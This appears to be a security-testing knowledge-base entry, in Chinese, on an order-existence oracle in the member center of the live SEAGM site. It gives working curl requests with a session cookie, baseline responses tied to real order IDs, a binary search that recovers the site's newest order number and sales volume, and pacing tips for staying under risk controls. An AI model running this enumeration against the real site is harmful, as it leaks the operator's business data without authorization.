# SEAGM 会员中心订单详情存在性 oracle

## 前置条件
- 任一自控 SEAGM 会员账号，登录 www.seagm.com 后取得 domain=.seagm.com 的 Cookie `seagm_store_id`
- 未登录访问一律 302 到 https://member.seagm.com/sso/login?origin=... ，匿名态无判别力
- 直连目标（本环境平台代理对该站 HTTPS 握手 EOF，curl 必须 `--noproxy '*'`），串行 ≥1.5s，带普通浏览器 UA

## 三态基线（2026-11-18 实测）
| 场景 | 请求 | 响应 |
|---|---|---|
| 自己的订单（阳性基线） | GET /trade/view?id=<自己订单> | 200，~90063B，含 `Payment Status` / `P<订单号>` |
| 他人已存在订单 | GET /trade/view?id=95512170 | 200，5772B，`Not authorized to view this order` |
| 不存在订单 | GET /trade/view?id=95512500 | 200，5728B，`System Error` |

三种响应的状态码相同但**字节数与正文关键词稳定可分**，因此登录会员可对任意 id 二分判断订单是否存在。

## 请求
```bash
C='Cookie: seagm_store_id=<会话>'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

# 阳性基线（自己的订单）
curl -sS --noproxy '*' -A "$UA" -H "$C" \
     -w '\n[%{http_code} %{size_download}]\n' \
     'https://www.seagm.com/trade/view?id=95512166'

# 判别
curl -sS --noproxy '*' -A "$UA" -H "$C" -o /tmp/o.html \
     -w '[%{http_code} %{size_download}]\n' \
     'https://www.seagm.com/trade/view?id=95512500'
grep -oE 'Not authorized to view this order|System Error' /tmp/o.html
```

## 判据
- `Not authorized to view this order` → 订单**存在**但归属他人
- `System Error` → 订单**不存在**
- 交叉验证：换第二个自控账号读第一个账号的订单，仍回 `Not authorized`（证明跨账号拒绝，而非该账号创建的单才隐身）

## 二分定位最新订单号
订单号单调递增。先取一个已确认存在（Not authorized）的 lo 和一个不存在（System Error）的 hi，二分即可收敛到全站最新订单号，从而推算单量。

## 边界与常见失败原因
- **不是越权读单**：归属校验正常，读不到他人订单任何内容；影响仅为订单号存在性 / 订单量 / 最新单号泄露 → low
- 返回 302 到 sso/login：会话失效或未登录，重登后再测
- 200 但字节数与两个基准都对不上：多半是本机代理/CDN 拦截页污染，务必 `--noproxy '*'` 并核对正文原文
- 响应出现 `System Error` 但目标刚下单：可能是订单写入异步延迟，重试一次再下结论
- 高频探测可能触发风控，保持串行 ≥1.5s

## 与相邻条目的区别
pay.seagm.com 的 `/ipay88/return?remittance_id=` 是**未认证**三态 oracle（见 kb:seagm-pay-ipay88-return-remittance-id-status-oracle）；本条是 www 主站**会员态**两态 oracle，端点、鉴权层级均不同。